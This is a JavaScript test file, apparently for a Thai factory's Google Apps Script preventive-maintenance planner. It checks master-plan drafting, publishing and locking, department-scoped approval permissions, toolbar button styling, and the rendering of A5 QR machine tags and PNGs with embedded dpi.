  assert.deepStrictEqual(left, ["2026/M1/ปีเก่า", "2027/M1/เหลืองานเดียว", "2027/M2/ล้าง"], "เครื่องอื่นและปีอื่นต้องไม่ถูกแตะ");
  gas.apiPmDraftSave("lead", 2027, "M2", []);
  assert.ok(!J(draft.data.slice(1)).some((r) => r[1] === "M2"), "ส่งรายการว่าง = ล้างเครื่องนี้ออกจากร่าง");
  const g = gas.apiPmDraftGet("lead", 2027);
  assert.deepStrictEqual([g.rows.length, g.locked, g.prev], [1, null, null]);
  assert.deepStrictEqual(J(g.rows[0]), { machine: "M1", task: "เหลืองานเดียว", freq: "6 เดือน", start: 1, owner: "ช่างชล", hours: 2 });
  assert.throws(() => gas.apiPmDraftGet("tech", 2027), /ไม่มีสิทธิ์/);
  locks = { "2027": { at: "x", by: "y", count: 1, hours: 0 }, "2026": { at: "a", by: "b", count: 9, hours: 0 } };
  assert.throws(() => gas.apiPmDraftSave("lead", 2027, "M1", [it("ก", "1 เดือน", 1)]), /ล็อกไปแล้ว/, "ปีที่ล็อกแล้วแก้ร่างไม่ได้");
  assert.deepStrictEqual(J(gas.apiPmDraftGet("lead", 2027).prev), { year: 2026, count: 9 });
  locks = {};

  // ── ส่งเข้าปฏิทิน ──
  setup();
  assert.throws(() => gas.apiPmDraftPublish("lead", 2027, false), /ยังไม่มีหัวข้อ/);
  gas.apiPmDraftSave("lead", 2027, "M1", [it("ตรวจไฟ", "3 เดือน", 1, { hours: 2, owner: "ช่างชล" }), it("จารบี", "1 เดือน", 3, { hours: 1, owner: "" })]);
  gas.apiPmDraftSave("lead", 2027, "M2", [it("ล้างฟิลเตอร์", "1 ปี", 49 - 1, { hours: 8, owner: "ช่างเอก" })]);
  const pv = gas.apiPmDraftPublish("lead", 2027, false);
  assert.deepStrictEqual([pv.count, pv.added, pv.adopted, pv.committed, J(pv.unmatched), J(pv.errors)], [4 + 12 + 1, 17, 0, false, [], []], "3 เดือน 4 ครั้ง + 1 เดือน 12 ครั้ง + 1 ปี 1 ครั้ง");
  assert.strictEqual(cal.data.length, 1, "ดูตัวอย่างห้ามเขียนปฏิทิน");
  assert.throws(() => gas.apiPmDraftPublish("lead", 2027, true), /ไม่มีสิทธิ์/, "หัวหน้างานส่งเข้าปฏิทิน (ล็อก) ไม่ได้");
  assert.throws(() => gas.apiPmDraftPublish("tech", 2027, false), /ไม่มีสิทธิ์/);
  assert.strictEqual(ms.data.length, 1);
  const ok = gas.apiPmDraftPublish("boss", 2027, true);
  assert.deepStrictEqual([ok.committed, ok.count], [true, 17]);
  const rowsOf = (m) => cal.data.slice(1).filter((r) => r[at("เครื่องจักร")] === m);
  const ti = rowsOf("M1").filter((r) => r[at("งาน PM")] === "ตรวจไฟ");
  assert.deepStrictEqual(J(ti.map((r) => day(r[at("วันที่ตามแผนแม่บท")]))), ["2027-01-01", "2027-04-01", "2027-07-01", "2027-10-01"], "3 เดือน เริ่ม ม.ค. W1 → ทุกไตรมาส");
  assert.ok(ti.every((r) => r[at("ความถี่แผนแม่บท")] === "3 เดือน" && r[at("ชั่วโมงที่วางแผน")] === 2 && r[at("ผู้รับผิดชอบ")] === "ช่างชล"), "ชั่วโมง/ผู้รับผิดชอบ/ความถี่ติดไปทุกครั้ง");
  const gr = rowsOf("M1").filter((r) => r[at("งาน PM")] === "จารบี");
  assert.strictEqual(gr.length, 12);
  assert.strictEqual(day(gr[0][at("วันที่ตามแผนแม่บท")]), "2027-01-15", "เริ่ม W3 = วันที่ 15-21 → วันทำงานแรก (15 ม.ค. 2027 เป็นวันศุกร์)");
  assert.strictEqual(day(rowsOf("M2")[0][at("วันที่ตามแผนแม่บท")]), "2027-12-22", "ช่อง 48 = ธ.ค. W4 (22-31) → พุธ 22");
  assert.strictEqual(ms.data[1][3], 17);
  assert.strictEqual(ms.data[1][4], 4 * 2 + 12 * 1 + 8, "ชั่วโมงรวม = ชั่วโมง x จำนวนครั้ง");
  assert.ok(audits.some((a) => /ส่งร่างแผนแม่บท PM ปี 2027 เข้าปฏิทิน/.test(a)));
  locks = { "2027": { at: "x", by: "y", count: 17, hours: 0 } };
  assert.throws(() => gas.apiPmDraftPublish("boss", 2027, true), /ล็อกไปแล้ว/);
  locks = {};

  // ── ร่างผิด (เครื่องถูกลบออกจากทะเบียนหลังตั้งร่าง) ต้องไม่ล็อก ──
  setup([], [[2027, "ผี", "งาน", "1 เดือน", 1, "", 0]]);
  const pm = gas.apiPmDraftPublish("lead", 2027, false);
  assert.deepStrictEqual(J(pm.unmatched), ["ผี"]);
  assert.throws(() => gas.apiPmDraftPublish("boss", 2027, true), /แก้ให้หมดก่อนล็อก/);
  assert.strictEqual(ms.data.length, 1);

  // ── ตั้งต้นจากแผนแม่บทปีก่อน ──
  const mrow = (id, m, t, f, master, st, extra) => row(Object.assign({ "รหัส": id, "เครื่องจักร": m, "งาน PM": t, "ความถี่แผนแม่บท": f, "วันที่ตามแผนแม่บท": D(master), "วันที่วางแผน": D(master), "สถานะ": st || "วางแผนไว้", "ชั่วโมงที่วางแผน": 4, "ผู้รับผิดชอบ": "" }, extra || {}));
  setup([
    mrow("PM-10", "M1", "ตรวจ", "3 เดือน", "2026-01-02", "เสร็จแล้ว", { "ผู้รับผิดชอบ": "ช่างชล" }),
    mrow("PM-11", "M1", "ตรวจ", "3 เดือน", "2026-04-02"),
    mrow("PM-5", "M1", "ล้าง", "1 เดือน", "2026-02-10", "เลื่อน"),
    mrow("PM-6", "M1", "ล้าง", "1 เดือน", "2026-02-10", "วางแผนไว้", { "วันที่วางแผน": D("2026-02-17"), "ชั่วโมงที่วางแผน": 0 }),
    mrow("PM-7", "M2", "เลิกใช้", "1 ปี", "2026-05-05", "ยกเลิก"),
    mrow("PM-8", "M2", "ไม่มีป้าย", "", "2026-06-06"),
    mrow("PM-9", "M2", "ปีอื่น", "1 ปี", "2025-06-06"),
  ]);
  assert.throws(() => gas.apiPmDraftSeedLast("lead", 2027, false), /ยังไม่มีแผนแม่บทที่ล็อกแล้ว/, "ปีก่อนยังไม่ล็อก = ไม่มีของให้ใช้");
  locks = { "2026": { at: "a", by: "b", count: 5, hours: 0 } };
  assert.throws(() => gas.apiPmDraftSeedLast("tech", 2027, false), /ไม่มีสิทธิ์/);
  const sd = gas.apiPmDraftSeedLast("lead", 2027, false);
  assert.strictEqual(sd.seeded, 2);
  assert.deepStrictEqual(J(draft.data.slice(1)), [[2027, "M1", "ล้าง", "1 เดือน", 6, "", 4], [2027, "M1", "ตรวจ", "3 เดือน", 1, "ช่างชล", 4]],
    "เรียงตามลำดับที่ลงไว้ปีก่อน (รหัสน้อยก่อน) · สัปดาห์เริ่ม = สัปดาห์แรกที่เคยวาง (10 ก.พ. = W2 = ช่อง 6) · ชั่วโมงเอาค่ามากสุด · ยกเลิกทั้งหมด/ไม่มีป้ายความถี่ ไม่ยกมา");
  assert.throws(() => gas.apiPmDraftSeedLast("lead", 2027, false), /ยืนยันทับ/, "ร่างไม่ว่างต้องยืนยันก่อนทับ");
  draft.data.push([2027, "M3", "ที่ผู้ใช้ตั้งเอง", "1 ปี", 5, "", 0]);
  assert.strictEqual(gas.apiPmDraftSeedLast("lead", 2027, true).seeded, 2);
  assert.ok(!J(draft.data.slice(1)).some((r) => r[1] === "M3"), "ทับแล้วของที่ตั้งเองในปีนี้หายตามที่ยืนยัน");
  draft.data.push([2028, "M3", "ปีอื่นต้องไม่ถูกแตะ", "1 ปี", 5, "", 0]);
  gas.apiPmDraftSeedLast("lead", 2027, true);
  assert.ok(J(draft.data.slice(1)).some((r) => r[0] === 2028), "ทับเฉพาะร่างของปีนี้");
  locks = { "2026": { at: "a", by: "b", count: 5, hours: 0 }, "2027": { at: "a", by: "b", count: 5, hours: 0 } };
  assert.throws(() => gas.apiPmDraftSeedLast("lead", 2027, true), /ล็อกไปแล้ว/);

  // ── ตั้งต้นร่างจากชีต "แผน PM" (ไม่ล็อกเลย — ให้แก้ในตัวแก้ร่างก่อน) ──
  const prow = (m, task, cycle, extra) => Object.assign({ "เครื่องจักร": m, "งาน PM": task, "รอบ (วัน)": cycle, "ใช้งาน": "ใช่", "ทำครั้งล่าสุด": D("2026-12-31"), "ผู้รับผิดชอบ": "ช่างชล", "ชั่วโมงที่วางแผน": 3 }, extra || {});
  const seedCal = () => [
    mrow("PM-1", "M1", "ตรวจ", "", "", "วางแผนไว้", { "วันที่วางแผน": D("2027-03-10"), "วันที่ตามแผนแม่บท": "", "ชั่วโมงที่วางแผน": 0 }),
    mrow("PM-2", "M1", "ปรับน้ำมัน", "", "", "วางแผนไว้", { "วันที่วางแผน": D("2027-05-05"), "วันที่ตามแผนแม่บท": "" }),
  ];
  setup(seedCal());
  planRows = [
    prow("M1", "ตรวจ", 90, { "ทำครั้งล่าสุด": D("2026-12-20") }),
    prow("M2", "จารบี", 30, { "ผู้รับผิดชอบ": "ช่างเอก", "ชั่วโมงที่วางแผน": 1 }),
    prow("M2", "ยังไม่ใส่รอบ", 0),
    prow("ผี", "ไม่ตรงทะเบียน", 30),
    prow("M2", "เลิกใช้", 30, { "ใช้งาน": "ไม่" }),
  ];
  assert.throws(() => gas.apiPmDraftSeedSheet("tech", 2027, false), /ไม่มีสิทธิ์/, "ต้องหัวหน้างานขึ้นไป");
  const ss1 = gas.apiPmDraftSeedSheet("lead", 2027, false);
  assert.strictEqual(ss1.seeded, 2);
  assert.deepStrictEqual(J(draft.data.slice(1)), [[2027, "M1", "ตรวจ", "3 เดือน", 10, "ช่างชล", 3], [2027, "M2", "จารบี", "1 เดือน", 4, "ช่างเอก", 1]],
    "เรียงตามชีตแผน PM · รอบ 30 วัน=1 เดือน เริ่ม 30 ม.ค.=W4 · รอบ 90 วัน=3 เดือน สัปดาห์เริ่ม = ครั้งแรกสุดรวมที่อยู่ในปฏิทินแล้ว (10 มี.ค. = ช่อง 10) · ชั่วโมง/ผู้รับผิดชอบติดมา");
  assert.strictEqual(cal.data.length, 3, "แค่ตั้งต้นร่าง ห้ามเขียนปฏิทิน");
  assert.strictEqual(ms.data.length, 1, "ห้ามล็อก");
  const skp = J(ss1.skipped).join("\n");
  assert.ok(/ยังไม่ได้ใส่รอบ/.test(skp) && /ไม่ตรงทะเบียน/.test(skp) && /ปรับน้ำมัน/.test(skp), "บอกงานที่ข้ามพร้อมเหตุผล รวมงานในปฏิทินที่เดาความถี่ไม่ได้: " + skp);
  assert.ok(!/เลิกใช้/.test(skp), "งานที่ปิดใช้ไม่ถือว่าข้าม");
  // ร่างที่ได้ต้องส่งเข้าปฏิทินต่อได้เลย (ตัวอย่าง)
  const pv2 = gas.apiPmDraftPublish("lead", 2027, false);
  assert.deepStrictEqual([pv2.committed, J(pv2.errors)], [false, []]);
  // ร่างมีของแล้วต้องยืนยันทับ · ทับเฉพาะปีนี้
  assert.throws(() => gas.apiPmDraftSeedSheet("lead", 2027, false), /ยืนยันทับ/);
  draft.data.push([2027, "M3", "ที่ผู้ใช้ตั้งเอง", "1 ปี", 5, "", 0], [2028, "M3", "ปีอื่น", "1 ปี", 5, "", 0]);
  assert.strictEqual(gas.apiPmDraftSeedSheet("lead", 2027, true).seeded, 2);
  const after = J(draft.data.slice(1));
  assert.ok(!after.some((r) => r[1] === "M3" && r[0] === 2027) && after.some((r) => r[0] === 2028), "ทับเฉพาะร่างปีนี้");
  assert.ok(audits.some((a) => /ตั้งต้นร่างแผนแม่บท 2027 จากชีตแผน PM/.test(a)));
  locks = { "2027": { at: "a", by: "b", count: 1, hours: 0 } };
  assert.throws(() => gas.apiPmDraftSeedSheet("lead", 2027, true), /ล็อกไปแล้ว/);
  locks = {};

  // ── ผู้จัดการแผนก (DM): อนุมัติเลื่อนแผน/ล็อกแผนแม่บทได้เฉพาะเครื่องในสถานีของแผนกตัวเอง · GM/DGM/ADMIN/DM ที่เว้นว่าง = ทั้งโรงงาน ──
  gas.machines_ = () => [{ name: "M1", owner: "EXT" }, { name: "M2", owner: "UV" }, { name: "M3", owner: "" }];
  Object.assign(USERS, {
    dmExt: { name: "ผจก.แผนก EXT", role: "DM", station: "EXT" }, dmTwo: { name: "ผจก.แผนก สอง", role: "DM", station: "UV, EXT" },
    dmAll: { name: "ผจก.แผนกทั้งหมด", role: "DM", station: "" }, gm: { name: "ผจก.โรงงาน", role: "GM", station: "EXT" },
  });
  assert.deepStrictEqual(J(gas.deptStations_(USERS.dmTwo)), ["UV", "EXT"], "DM หลายสถานีคั่นจุลภาค");
  assert.strictEqual(gas.deptStations_(USERS.dmAll), null, "DM ที่เว้นว่าง = ทั้งโรงงาน");
  assert.strictEqual(gas.deptStations_(USERS.gm), null, "GM ไม่ถูกจำกัด แม้ช่องสถานีมีค่า");
  assert.strictEqual(gas.deptStations_({ role: "LEAD", station: "EXT" }), null);
  assert.deepStrictEqual([gas.canApproveMachine_(USERS.dmExt, "M1"), gas.canApproveMachine_(USERS.dmExt, "M2"), gas.canApproveMachine_(USERS.dmExt, "M3"), gas.canApproveMachine_(USERS.dmAll, "M2"), gas.canApproveMachine_(USERS.gm, "M2"), gas.canApproveMachine_({ role: "LEAD", station: "" }, "M1")],
    [true, false, false, true, true, false], "เครื่องที่ไม่มีสถานี (M3) อยู่นอกแผนกของ DM ที่ระบุสถานี · LEAD อนุมัติไม่ได้เลย");

  // ตีกลับคำขอเลื่อน
  const pend = (id, m) => row({ "รหัส": id, "เครื่องจักร": m, "งาน PM": "ตรวจ", "วันที่วางแผน": D("2027-03-10"), "สถานะ": gas.PM_PENDING, "วันที่ขอเลื่อนไป": D("2027-03-17"), "เหตุผลที่เลื่อน": "ติดงาน" });
  setup([pend("PM-1", "M1"), pend("PM-2", "M2")]);
  assert.throws(() => gas.apiPmReject("dmExt", "PM-2", "ไม่ว่าง"), /แผนกตัวเอง \(EXT\)/, "DM EXT ตีกลับเครื่องสถาน UV ไม่ได้");
  assert.throws(() => gas.apiPmApprove("dmExt", "PM-2"), /แผนกตัวเอง/, "อนุมัติก็เช่นกัน");
  assert.strictEqual(cal.data[2][at("สถานะ")], gas.PM_PENDING, "ถูกปฏิเสธต้องไม่แตะแถว");
  assert.strictEqual(gas.apiPmReject("dmExt", "PM-1", "ไม่ว่าง").ok, true, "เครื่องในแผนกตัวเองทำได้");
  assert.strictEqual(gas.apiPmReject("gm", "PM-2", "ไม่ว่าง").ok, true, "GM ไม่ถูกจำกัด");

  // คิวรออนุมัติในปฏิทิน: DM เห็นเฉพาะของแผนกตัวเอง
  setup([pend("PM-1", "M1"), pend("PM-2", "M2")]);
  const qOf = (tk) => gas.apiPmCalendar(tk, 2027, 3);
  assert.deepStrictEqual([J(qOf("dmExt").pending.map((x) => x.id)), qOf("dmExt").pendingTotal], [["PM-1"], 1], "DM EXT เห็นคำขอของ M1 เท่านั้น");
  assert.deepStrictEqual([qOf("gm").pending.length, qOf("gm").pendingTotal, qOf("dmAll").pendingTotal], [2, 2, 2], "GM / DM เว้นว่างเห็นทั้งหมด");

  // ล็อกแผนแม่บท (ผ่านจุดเดียวกันทุกทาง)
  setup([], [[2027, "M1", "ตรวจ", "1 เดือน", 1, "", 0], [2027, "M2", "ล้าง", "1 เดือน", 1, "", 0]]);
  assert.throws(() => gas.apiPmDraftPublish("dmExt", 2027, true), /การล็อกแผนแม่บท.*M2 \(สถานี UV\)/, "แผนมีเครื่องนอกแผนก → DM ล็อกไม่ได้");
  assert.strictEqual(ms.data.length, 1, "ล็อกไม่ผ่านต้องไม่บันทึกการล็อก");
  assert.strictEqual(cal.data.length, 1, "และไม่เขียนปฏิทิน");
  assert.strictEqual(gas.apiPmDraftPublish("dmExt", 2027, false).committed, false, "ดูตัวอย่างได้ไม่จำกัด");
  setup([], [[2027, "M1", "ตรวจ", "1 เดือน", 1, "", 0]]);
  assert.strictEqual(gas.apiPmDraftPublish("dmExt", 2027, true).committed, true, "ทุกเครื่องอยู่ในแผนก → ล็อกได้");
  setup([], [[2027, "M1", "ตรวจ", "1 เดือน", 1, "", 0], [2027, "M2", "ล้าง", "1 เดือน", 1, "", 0]]);
  assert.strictEqual(gas.apiPmDraftPublish("dmTwo", 2027, true).committed, true, "DM สองสถานีครอบคลุมทั้งแผน");
  setup([], [[2027, "M1", "ตรวจ", "1 เดือน", 1, "", 0], [2027, "M2", "ล้าง", "1 เดือน", 1, "", 0]]);
  assert.strictEqual(gas.apiPmDraftPublish("dmAll", 2027, true).committed, true, "DM ที่เว้นว่าง = ทั้งโรงงาน");
  setup([], [[2027, "M1", "ตรวจ", "1 เดือน", 1, "", 0], [2027, "M2", "ล้าง", "1 เดือน", 1, "", 0]]);
  assert.strictEqual(gas.apiPmDraftPublish("gm", 2027, true).committed, true, "GM ล็อกได้ทั้งโรงงาน");
  // ครั้งในปฏิทินที่จะถูกรับรองก็นับ (ไม่ใช่แค่แถวใหม่)
  setup([row({ "รหัส": "PM-9", "เครื่องจักร": "M2", "งาน PM": "ล้าง", "วันที่วางแผน": D("2027-02-15"), "สถานะ": gas.PM_PLANNED })], [[2027, "M1", "ตรวจ", "1 เดือน", 1, "", 0], [2027, "M2", "ล้าง", "1 ปี", 7, "", 0]]);
  const pvAd = gas.apiPmDraftPublish("lead", 2027, false);
  assert.deepStrictEqual([pvAd.adopted, pvAd.added], [1, 12], "ตั้งต้นให้แน่ใจว่า M2 เข้ามาทางการรับรองครั้งเดิมอย่างเดียว (ไม่มีแถวใหม่ของ M2)");
  assert.throws(() => gas.apiPmDraftPublish("dmExt", 2027, true), /M2/, "ครั้งเดิมของเครื่องนอกแผนกที่ต้องรับรองก็นับ");
  locks = {};

  // ── ตัวกางตารางอัตโนมัติ: ปีที่ล็อกแล้ว งานที่อยู่ในแผนแม่บทไม่ถูกเติมซ้ำ · งานนอกแผนยังกางได้ ──
  const L2027 = { "2027": { at: "a", by: "b", count: 1, hours: 0 } };
  const built = [];
  const runBuild = (calRows, plans, lk) => {
    locks = lk; built.length = 0;
    gas.readSheet_ = () => plans;
    gas.pmRows_ = () => ({ rows: calRows.map((r) => r.slice()), head: H, sheet: { getLastRow: () => calRows.length + 1, getRange: () => ({ setValues: (v) => v.forEach((x) => built.push(x)) }) } });
    gas.pmBuildSchedule_(14, "t");
    return built.map((r) => r[at("เครื่องจักร")] + "|" + day(r[at("วันที่วางแผน")]));
  };
  const planOf = (m, t, last) => ({ "เครื่องจักร": m, "งาน PM": t, "รอบ (วัน)": 30, "ทำครั้งล่าสุด": last, "ผู้รับผิดชอบ": "", "ใช้งาน": "ใช่" });
  const covered = [mrow("PM-1", "M1", "ตรวจ", "1 เดือน", "2027-01-15")];
  const out1 = runBuild(covered, [planOf("M1", "ตรวจ", ""), planOf("M2", "อื่น", D("2026-11-10"))], L2027);
  assert.ok(!out1.some((x) => x.startsWith("M1|2027")), "งานที่อยู่ในแผนแม่บทปี 2027 ห้ามถูกเติมแถวเองในปี 2027");
  assert.ok(out1.some((x) => x.startsWith("M2|2027-")), "งานที่ไม่อยู่ในแผนแม่บท (เพิ่มกลางปี) ยังกางได้ตามเดิม");
  assert.ok(out1.some((x) => x.startsWith("M2|2026-12")), "ปีที่ยังไม่ล็อกกางตามปกติ");
  assert.ok(out1.some((x) => x.startsWith("M1|2028-")), "งานที่อยู่ในแผนแม่บทปี 2027 ยังกางต่อเข้าปี 2028 (ปียังไม่ล็อก) ได้ตามปกติ");
  const out2 = runBuild(covered, [planOf("M1", "ตรวจ", "")], {});
  assert.ok(out2.some((x) => x.startsWith("M1|2027")), "ไม่ล็อก = กางตามเดิม");
}

// ปุ่มสลับ ปฏิทิน/แผนแม่บท ต้องไม่อยู่ใน .scope-bar (renderScopeBars เขียนทับทุก .scope-bar ด้วยชิปขอบเขตงาน)
{
  const idx = fs.readFileSync("gas/index.html", "utf8"), sty = fs.readFileSync("gas/styles.html", "utf8");
  const m = idx.match(/<div class="([^"]*)"[^>]*>\s*<button[^>]*id="pmViewCal"/);
  assert.ok(m, "หาแถบปุ่มสลับมุมมองไม่เจอ");
  assert.ok(!/\bscope-bar\b/.test(m[1]), "แถบสลับมุมมองใช้คลาส scope-bar → ถูกเขียนทับจนปุ่มหาย");
  assert.ok(new RegExp("\\." + m[1].split(" ")[0] + "\\b").test(sty), "คลาสของแถบสลับมุมมองต้องมี CSS");
}
// แถบปุ่มหน้าแผน PM: ปุ่มหลักสีเขียวเท่านั้นที่ไม่ใช่ปุ่มรอง · ไม่มีปุ่มที่ใส่สีเองคนละสี · ความสูงมาจากสเกลกลาง
{
  const idx = fs.readFileSync("gas/index.html", "utf8"), sty = fs.readFileSync("gas/styles.html", "utf8");
  const ids = ["pmPrev", "pmNext", "pmToday", "pmPlanBtn", "pmBuildBtn", "pmTidyBtn", "pmSheetBtn", "pmLineBtn", "pmReportBtn", "pmMPrev", "pmMNext", "pmMBuildBtn", "pmMImportBtn", "pmMPrintBtn", "pmMCopyBtn", "mpSeedBtn", "mpCopyBtn", "mpPublishBtn", "mpAdd", "mpSave"];
  const primary = ["pmPlanBtn", "pmMPrintBtn", "mpPublishBtn", "mpSave"];
  for (const id of ids) {
    const m = idx.match(new RegExp('<button[^>]*id="' + id + '"[^>]*>'));
    assert.ok(m, "ไม่พบปุ่ม " + id);
    assert.ok(!/style="[^"]*background/.test(m[0]), id + " ใส่สีพื้นเอง → แถบปุ่มกลับไปหลายสี");
    assert.strictEqual(/\bbtn-sec\b/.test(m[0]), !primary.includes(id), id + " ต้องเป็น" + (primary.includes(id) ? "ปุ่มหลัก" : "ปุ่มรอง"));
  }
  assert.ok(/\.btn-sec \{[^}]*var\(--line-strong\)/.test(sty) && /\.btn-ico \{[^}]*var\(--h-ctl\)/.test(sty), "ปุ่มรอง/ปุ่มไอคอนต้องมี CSS");
}
// QR และแท็กติดเครื่อง (A5): ขนาด · PNG ฝัง 300 dpi · ลิงก์ที่ใช้ · ข้อความเตือน · พิมพ์ A5
{
  const J2 = (o) => JSON.parse(JSON.stringify(o));
  const app = fs.readFileSync("gas/app.html", "utf8"), sty = fs.readFileSync("gas/styles.html", "utf8");
  const src = app.slice(app.indexOf("/* ═══════════ QR และแท็กติดหน้าเครื่อง"), app.indexOf("function admMachForm() {"));
  assert.ok(src.length > 3000, "ไม่พบบล็อก QR/แท็ก");

  // ขนาด A5 ที่ 300 dpi: 148 x 210 มม. (แท็กแนวนอนสลับ)
  const px = (mm) => Math.round(mm / 25.4 * 300);
  const drawn = [];                                     /* ข้อความที่แท็กวาดลงผ้าใบ [ข้อความ, x, y] */
  const gStub = new Proxy({}, { get: (t, k) => (k === "measureText" ? (x) => ({ width: String(x).length * 30 }) : k === "fillText" ? (x, px, py) => drawn.push([String(x), px, py])
    : k === "createLinearGradient" ? () => ({ addColorStop() {} }) : (k in t ? t[k] : () => {})), set: (t, k, v) => { t[k] = v; return true; } });
  const ctx = { ADM: { resp: [] }, document: { fonts: { load: async () => {} }, getElementById: () => null, createElement: () => ({ width: 0, height: 0, getContext: () => gStub }) }, CONFIG: { webAppUrl: "https://x.test/exec", formUrl: "https://forms.test/g", companyName: "บ", systemName: "ร" },
    atob, Blob, Uint8Array, DataView, Math, String, URL, setTimeout, ensureQr: async () => {}, paramStat: null, gsAuth: async () => ({ formUrl: "https://param.test/exec" }),
    paramUrlFor: (n) => "https://param.test/exec?app=cond&n=" + encodeURIComponent(n), safeFileName: (s) => s, window: {}, Image: function () {} };
  vm.createContext(ctx);
  vm.runInContext(src + "\nthis.api = { TAG_PX, TAG_KIND, tagWrap, tagFit, tagPngBlob, tagCrc32, admMachTag, tagDrawNameTag, respList, qrA5Open, qrA5Fill, qrA5Pick, qrA5Click };", ctx);
  const A = ctx.api;
  assert.deepStrictEqual([A.TAG_PX.w, A.TAG_PX.h, A.TAG_PX.dpi], [px(148), px(210), 300], "A5 แนวตั้ง 148 x 210 มม. ที่ 300 dpi");

  // ตัดบรรทัด/ปรับขนาดตัวอักษร (สตับ measureText = 10px ต่อตัวอักษร ตามขนาดฟอนต์ 100)
  const g = { font: "800 100px x", measureText(s) { const px = +/(\d+)px/.exec(this.font)[1]; return { width: s.length * px / 10 }; } };
  g.font = "800 100px x";
  const w1 = A.tagWrap(g, "ab cd efgh", 55, 3);
  assert.deepStrictEqual([J2(w1.lines), w1.cut], [["ab cd", "efgh"], false], "ตัดที่ช่องว่างก่อน");
  const w2 = A.tagWrap(g, "ชื่อยาวมากมากมากมากมาก", 50, 2);
  assert.ok(w2.cut && w2.lines.length === 2 && w2.lines[1].endsWith("…"), "เกินจำนวนบรรทัดต้องตัดด้วย …");
  const f1 = A.tagFit(g, "abcdefghij", 500, 2, 100, 40, 800);
  assert.ok(f1.px <= 100 && f1.px >= 40 && f1.lines.length <= 2, "เลือกขนาดที่พอดี");
  const f2 = A.tagFit(g, "abcdefghij", 60, 2, 100, 40, 800, null, 40);
  assert.deepStrictEqual([f2.lines.length, f2.px], [1, 60], "oneMin: มีขนาดที่อยู่บรรทัดเดียวได้ก็เอาบรรทัดเดียว (ใหญ่สุดที่พอดี)");
  const f3 = A.tagFit(g, "abcdefghij abcdefghij", 600, 3, 100, 20, 800, 100);
  assert.ok(f3.px < 100 && f3.lines.length * f3.px * 1.16 <= 100, "จำกัดความสูงรวมได้ ไม่ล้นกรอบ");

  // PNG ฝัง dpi: แทรก pHYs หลัง IHDR · ส่วนอื่นเหมือนเดิม · CRC ถูก
  const ONE = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
  const blob = A.tagPngBlob({ toDataURL: () => "data:image/png;base64," + ONE }, 300);
  PENDING.push((async () => {
    const out = Buffer.from(await blob.arrayBuffer()), src0 = Buffer.from(ONE, "base64");
    assert.strictEqual(out.length, src0.length + 21);
    assert.ok(out.subarray(0, 33).equals(src0.subarray(0, 33)) && out.subarray(54).equals(src0.subarray(33)), "ส่วนที่เหลือของไฟล์ต้องเหมือนเดิมทุกไบต์");
    assert.deepStrictEqual([out.readUInt32BE(33), out.toString("latin1", 37, 41), out.readUInt32BE(41), out.readUInt32BE(45), out[49]], [9, "pHYs", 11811, 11811, 1], "300 dpi = 11811 พิกเซล/เมตร หน่วยเมตร");
    assert.strictEqual(out.readUInt32BE(50), require("zlib").crc32(out.subarray(37, 50)), "CRC ของ pHYs ถูกต้อง");
    assert.strictEqual(blob.type, "image/png");
  })());

  // แท็กเครื่อง A5: ผู้รับผิดชอบ (หลายคน) ต้องขึ้นบนแท็ก · วาดด้วยผ้าใบจำลอง ดูข้อความที่ถูกวาด
  PENDING.push((async () => {
    ctx.tagQrModel = async () => ({}); ctx.tagDrawQr = () => {};
    const tagTexts = async (d) => { drawn.length = 0; await A.tagDrawNameTag(d, "https://x.test/exec?m=1"); return drawn.map((x) => x[0]); };
    const base = { name: "Hot and cold mixer 2", code: "SM-B4-HC-02", owner: "EXT", location: "อาคาร B4", detail: "SWHL 500/100", provider: "Sky win" };
    let t = await tagTexts(base);
    assert.ok(!t.includes("ผู้รับผิดชอบเครื่อง"), "ไม่มีผู้รับผิดชอบ → ไม่มีช่องว่างโผล่บนแท็ก (หน้าตาเดิม)");
    const yOwner0 = drawn.find((x) => x[0] === "ผู้ดูแล (สถานี)")[2];
    t = await tagTexts(Object.assign({}, base, { responsible: "ช่างอทิป, วิชัย, สมศักดิ์" }));
    assert.ok(t.includes("ผู้รับผิดชอบเครื่อง"), "มีผู้รับผิดชอบ → หัวข้อขึ้นบนแท็ก");
    assert.ok(t.join("").includes("ช่างอทิป") && t.join("").includes("วิชัย") && t.join("").includes("สมศักดิ์"), "ชื่อช่างทุกคนอยู่บนแท็ก");
    const yResp = drawn.find((x) => x[0] === "ผู้รับผิดชอบเครื่อง")[2], yOwner1 = drawn.find((x) => x[0] === "ผู้ดูแล (สถานี)")[2];
    assert.ok(yResp < yOwner1, "แถวผู้รับผิดชอบอยู่เหนือกริดผู้ดูแล/อาคาร");
    assert.ok(yResp < yOwner0 + 1, "แถวผู้รับผิดชอบดันกริดลงไม่ได้ — ใช้ที่ว่างด้านบน ชื่อเครื่องยังอยู่ก่อนหน้านี้");
    for (const c of ["อาคาร", "ยี่ห้อ / รุ่น", "ผู้ให้บริการ"]) assert.ok(t.includes(c), "ช่องเดิม " + c + " ยังอยู่ครบ");
    const many = Array.from({ length: 12 }, (_, i) => "ช่างหมายเลข" + i).join(", ");
    t = await tagTexts(Object.assign({}, base, { responsible: many }));
    assert.ok(t.includes("ผู้รับผิดชอบเครื่อง") && t.join(" ").includes("Hot"), "12 คนเต็มแถว วาดได้ไม่พัง ชื่อเครื่องยังอยู่");
    const bottom = Math.max(...drawn.map((x) => x[2]));
    assert.ok(bottom < A.TAG_PX.w, "ไม่มีข้อความตกขอบล่างของแท็ก");
  })());

  // ปุ่มดาวน์โหลด/พิมพ์: ลิงก์ที่ใช้ + ข้อความเตือน
  const els = { admMTagMsg: { textContent: "", className: "" } };
  const form = { admMRespIn: "", admMName: "Mixer 2", admMCode: "SM-02", admMLoc: "B4", admMDetail: "", admMProv: "", admMOwner: "EXT", admMCheckUrl: "", admMParamUrl: "" };
  ctx.document.getElementById = (id) => els[id] || null;
  const D = () => ({ name: form.admMName.trim(), code: form.admMCode.trim(), location: form.admMLoc, detail: form.admMDetail, provider: form.admMProv,
                     owner: form.admMOwner, checkUrl: form.admMCheckUrl.trim(), paramUrl: form.admMParamUrl.trim(), responsible: "" });
  const calls = [];
  ctx.tagDrawPoster = async (k, d, url) => { calls.push(["poster", k, url, d.name, d.code]); return { cv: 1 }; };
  ctx.tagDrawNameTag = async (d, url) => { calls.push(["tag", url, d.owner]); return { cv: 2 }; };
  ctx.tagSavePng = (cv, name) => calls.push(["save", cv.cv, name]);
  ctx.tagPrintA5 = (cv, land) => calls.push(["print", cv.cv, land]);
